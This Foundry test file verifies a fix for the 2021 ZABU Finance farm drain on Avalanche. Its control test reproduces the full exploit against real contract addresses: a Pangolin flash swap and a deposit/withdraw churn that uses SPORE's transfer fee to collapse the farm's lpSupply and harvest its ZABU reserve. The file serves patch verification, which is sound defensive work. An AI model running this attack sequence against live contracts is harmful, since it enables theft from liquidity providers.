// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the ZABU Finance farm drain (Avalanche, Sept 2021).
//
// ZABUFarm 0xf61b...48C4 credits `user.amount += _amount` (the amount the caller asked to send)
// while SPORE, a 6% fee-on-transfer token, delivers only ~94% of it. Churning deposit(x) /
// withdraw(x) therefore bleeds the farm's real SPORE balance, which updatePool() uses as
// `lpSupply`, down to a few wei, and the next harvest divides the block reward by it.
//
// The fix (patch/src/ZABUFarm.sol) credits the amount the farm actually received:
//
//     uint256 balanceBefore = pool.lpToken.balanceOf(address(this));
//     pool.lpToken.safeTransferFrom(address(msg.sender), address(this), _amount);
//     _amount = pool.lpToken.balanceOf(address(this)).sub(balanceBefore);
//
// The farm's source is verified on Snowtrace/Routescan but not in the Playground bundle, so this
// is a forge-only patch: patch/build-runtime.py compiles the patched source with the explorer's
// settings (solc 0.6.12, optimizer off) into patch/runtime/<farm>.hex, which the tests etch.
//
// Run: _shared/run_poc.sh 2021-09-ZABU_exp -vv

interface IZABUFarmP {
    function deposit(uint256 _pid, uint256 _amount) external;
    function withdraw(uint256 _pid, uint256 _amount) external;
    function userInfo(uint256 _pid, address _user) external view returns (uint256 amount, uint256 rewardDebt);
    function pendingRewards(uint256 _pid, address _user) external view returns (uint256);
}

address constant ZABU_ADDR = 0xDd453dBD253fA4E5e745047d93667Ce9DA93bbCF;
address constant WAVAX_ADDR = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;
address constant SPORE_ADDR = 0x6e7f5C0b9f4432716bDd0a77a3601291b9D9e985;
address constant PNG_ADDR = 0x60781C2586D68229fde47564546784ab3fACA982;
address constant ROUTER_ADDR = 0xE54Ca86531e17Ef3616d22Ca28b0D458b6C89106;
address constant FARM_ADDR = 0xf61b4f980A1F34B55BBF3b2Ef28213Efcc6248C4;
uint256 constant PID = 38; // the SPORE pool

/// The PoC's `depositToken` helper (test/ZABU_exp.sol): seeds a small stake, then harvests it.
/// `buySPORE`/`stake`/`unstake` split depositSPORE() so the functionality test can measure each step.
contract ZABUStaker {
    IERC20 ZABU = IERC20(ZABU_ADDR);
    IERC20 WAVAX = IERC20(WAVAX_ADDR);
    IERC20 SPORE = IERC20(SPORE_ADDR);
    Uni_Router_V2 Router = Uni_Router_V2(ROUTER_ADDR);
    IZABUFarmP Farm = IZABUFarmP(FARM_ADDR);

    // Same as the PoC's depositSPORE(): buy SPORE with 1 WAVAX and stake all of it.
    function depositSPORE() external payable {
        buySPORE();
        Farm.deposit(PID, SPORE.balanceOf(address(this)));
    }

    // Same as the PoC's withdrawSPORE(): "withdraw" the farm's (collapsed) SPORE balance to harvest.
    function withdrawSPORE() external {
        Farm.withdraw(PID, SPORE.balanceOf(address(Farm)));
    }

    function buySPORE() public payable {
        address(WAVAX).call{value: 1 ether}("");
        address[] memory path = new address[](2);
        path[0] = address(WAVAX);
        path[1] = address(SPORE);
        WAVAX.approve(address(Router), type(uint256).max);
        SPORE.approve(address(Farm), type(uint256).max);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WAVAX.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    function stake(uint256 amount) external {
        Farm.deposit(PID, amount);
    }

    function unstake(uint256 amount) external {
        Farm.withdraw(PID, amount);
    }
}

contract ZABUPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf61b4f980a1f34b55bbf3b2ef28213efcc6248c4.hex";

    IERC20 ZABU = IERC20(ZABU_ADDR);
    IERC20 WAVAX = IERC20(WAVAX_ADDR);
    IERC20 SPORE = IERC20(SPORE_ADDR);
    IERC20 PNG = IERC20(PNG_ADDR);
    Uni_Router_V2 Router = Uni_Router_V2(ROUTER_ADDR);
    IZABUFarmP Farm = IZABUFarmP(FARM_ADDR);
    Uni_Pair_V2 PangolinPair1 = Uni_Pair_V2(0x0a63179a8838b5729E79D239940d7e29e40A0116); // SPORE WAVAX
    Uni_Pair_V2 PangolinPair2 = Uni_Pair_V2(0xad24a72ffE0466399e6F69b9332022a71408f10b); // SPORE PNG
    ZABUStaker helper;
    uint256 reserve0Pair1;
    uint256 reserve1Pair1;
    uint256 reserve0Pair2;
    uint256 reserve1Pair2;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 4_177_751);
        vm.label(FARM_ADDR, "ZABUFarm");
        vm.label(SPORE_ADDR, "SPORE");
        vm.label(ZABU_ADDR, "ZABU");
    }

    function _applyPatch() internal {
        vm.etch(FARM_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // --- the attack from test/ZABU_exp.sol (ContractTest.testExploit), split at the flash swap ---

    function _seedStake() internal {
        SPORE.approve(address(Farm), type(uint256).max);
        WAVAX.approve(address(Router), type(uint256).max);
        (reserve0Pair1, reserve1Pair1,) = PangolinPair1.getReserves();
        (reserve0Pair2, reserve1Pair2,) = PangolinPair2.getReserves();
        address(WAVAX).call{value: 2500 ether}("");
        helper = new ZABUStaker{salt: bytes32(uint256(1))}();
        helper.depositSPORE{value: 1 ether}();
        vm.roll(block.number + 900);
    }

    function _flashAmount() internal view returns (uint256) {
        return SPORE.balanceOf(address(PangolinPair1)) - 1 * 1e18;
    }

    function pangolinCall(address, uint256, uint256, bytes calldata) public {
        if (msg.sender == address(PangolinPair1)) {
            PangolinPair2.swap(0, reserve1Pair2 - 1 * 1e18, address(this), new bytes(1));
            uint256 amountSPORE0 = SPORE.balanceOf(address(this));
            SPORE.transfer(address(PangolinPair1), amountSPORE0);
            uint256 SPOREInPair1 = SPORE.balanceOf(address(PangolinPair1));
            uint256 WAVAXInPair1 = WAVAX.balanceOf(address(PangolinPair1));
            uint256 amountWAVAX = (
                reserve0Pair1 * reserve1Pair1 / ((SPOREInPair1 * 1000 - amountSPORE0 * 3 * 96 / 100) / 1000)
                    - WAVAXInPair1
            ) * 1000 / 997;
            WAVAX.transfer(address(PangolinPair1), amountWAVAX);
        }

        if (msg.sender == address(PangolinPair2)) {
            // reduce the farm's SPORE balance (its lpSupply) by churning deposit/withdraw
            while (SPORE.balanceOf(address(Farm)) > 1000) {
                uint256 amount = SPORE.balanceOf(address(this));
                if (SPORE.balanceOf(address(this)) * 6 / 100 > SPORE.balanceOf(address(Farm))) {
                    amount = SPORE.balanceOf(address(Farm)) * 100 / 6;
                }
                Farm.deposit(PID, amount);
                Farm.withdraw(PID, amount);
            }

            uint256 amountSPORE1 = SPORE.balanceOf(address(this)) / 3;
            SPORE.transfer(address(PangolinPair2), amountSPORE1);
            uint256 SPOREInPari2 = SPORE.balanceOf(address(PangolinPair2));
            uint256 PNGInPair2 = PNG.balanceOf(address(PangolinPair2));
            uint256 amountPNG = (
                reserve0Pair2 * reserve1Pair2 / ((SPOREInPari2 * 1000 - amountSPORE1 * 3 * 96 / 100) / 1000)
                    - PNGInPair2
            ) * 1000 / 997;
            address[] memory path = new address[](2);
            path[0] = address(WAVAX);
            path[1] = address(PNG);
            Router.swapTokensForExactTokens(amountPNG, WAVAX.balanceOf(address(this)), path, address(this), block.timestamp);
            PNG.transfer(address(PangolinPair2), PNG.balanceOf(address(this)));
        }
    }

    // --- tests ---

    /// Control: on the original farm the churn collapses the SPORE balance and the seeded stake
    /// harvests the farm's whole ZABU reserve.
    function test_vulnerable_rewardReserveDrained() public {
        uint256 farmZabuBefore = ZABU.balanceOf(FARM_ADDR);
        _seedStake();
        PangolinPair1.swap(_flashAmount(), 0, address(this), new bytes(1));
        emit log_named_uint("vulnerable: farm SPORE after churn (wei)", SPORE.balanceOf(FARM_ADDR));
        assertLe(SPORE.balanceOf(FARM_ADDR), 1000, "farm SPORE balance collapsed");

        vm.roll(block.number + 1001);
        helper.withdrawSPORE();

        emit log_named_decimal_uint("vulnerable: farm ZABU before", farmZabuBefore, 18);
        emit log_named_decimal_uint("vulnerable: helper ZABU harvested", ZABU.balanceOf(address(helper)), 18);
        emit log_named_decimal_uint("vulnerable: farm ZABU after", ZABU.balanceOf(FARM_ADDR), 18);
        assertGt(ZABU.balanceOf(address(helper)), 4_500_000_000 ether, "seeded stake harvested > 4.5B ZABU");
        assertLt(ZABU.balanceOf(FARM_ADDR), 1 ether, "farm reward reserve emptied");
    }

    /// Patched: the same attack. The churn's first withdraw(x) reverts because the farm now
    /// credited only what it received (~94% of x), so the whole flash swap reverts; the harvest
    /// call fails too, and the farm keeps its SPORE and its ZABU reserve.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 farmZabuBefore = ZABU.balanceOf(FARM_ADDR);
        _seedStake();
        uint256 farmSporeBefore = SPORE.balanceOf(FARM_ADDR);

        uint256 flashAmount = _flashAmount();
        vm.expectRevert(bytes("withdraw: not good"));
        PangolinPair1.swap(flashAmount, 0, address(this), new bytes(1));
        assertEq(SPORE.balanceOf(FARM_ADDR), farmSporeBefore, "farm SPORE balance untouched");

        vm.roll(block.number + 1001);
        vm.expectRevert(bytes("withdraw: not good"));
        helper.withdrawSPORE();

        emit log_named_decimal_uint("patched: farm SPORE (lpSupply)", SPORE.balanceOf(FARM_ADDR), 18);
        emit log_named_decimal_uint("patched: farm ZABU before", farmZabuBefore, 18);
        emit log_named_decimal_uint("patched: farm ZABU after", ZABU.balanceOf(FARM_ADDR), 18);
        emit log_named_decimal_uint("patched: helper ZABU", ZABU.balanceOf(address(helper)), 18);
        assertGt(SPORE.balanceOf(FARM_ADDR), 380_000 ether, "lpSupply stays at the real stake");
        assertEq(ZABU.balanceOf(address(helper)), 0, "no ZABU harvested");
        assertGt(ZABU.balanceOf(FARM_ADDR), farmZabuBefore * 999 / 1000, "farm keeps its reward reserve");
    }

    /// Patched: an honest staker is credited exactly what the farm received, can withdraw all of
    /// it, and harvests a normal reward (its share of 900 blocks of emissions).
    function test_patched_honestStakeCreditsReceivedAndHarvests() public {
        _applyPatch();
        ZABUStaker staker = new ZABUStaker();
        staker.buySPORE{value: 1 ether}();
        uint256 sent = SPORE.balanceOf(address(staker));
        uint256 farmBefore = SPORE.balanceOf(FARM_ADDR);

        staker.stake(sent);
        uint256 received = SPORE.balanceOf(FARM_ADDR) - farmBefore;
        (uint256 credited,) = Farm.userInfo(PID, address(staker));
        emit log_named_decimal_uint("honest: SPORE sent", sent, 18);
        emit log_named_decimal_uint("honest: SPORE received by farm = credited", credited, 18);
        assertEq(credited, received, "credited = amount the farm received");
        assertLt(credited, sent, "fee-on-transfer: less than sent");

        vm.roll(block.number + 900);
        uint256 pending = Farm.pendingRewards(PID, address(staker));
        staker.unstake(credited);

        (uint256 left,) = Farm.userInfo(PID, address(staker));
        emit log_named_decimal_uint("honest: pending ZABU", pending, 18);
        emit log_named_decimal_uint("honest: ZABU harvested", ZABU.balanceOf(address(staker)), 18);
        emit log_named_decimal_uint("honest: SPORE back", SPORE.balanceOf(address(staker)), 18);
        assertEq(left, 0, "position fully withdrawn");
        assertEq(ZABU.balanceOf(address(staker)), pending, "harvest = pendingRewards()");
        assertGt(pending, 0, "rewards accrue");
        assertLt(pending, 1_000_000 ether, "reward bounded by the stake's share of emissions");
        assertGt(SPORE.balanceOf(address(staker)), credited * 90 / 100, "principal returned (minus SPORE's fee)");
        assertGe(SPORE.balanceOf(FARM_ADDR), farmBefore, "farm balance still covers the other stakers");
    }
}
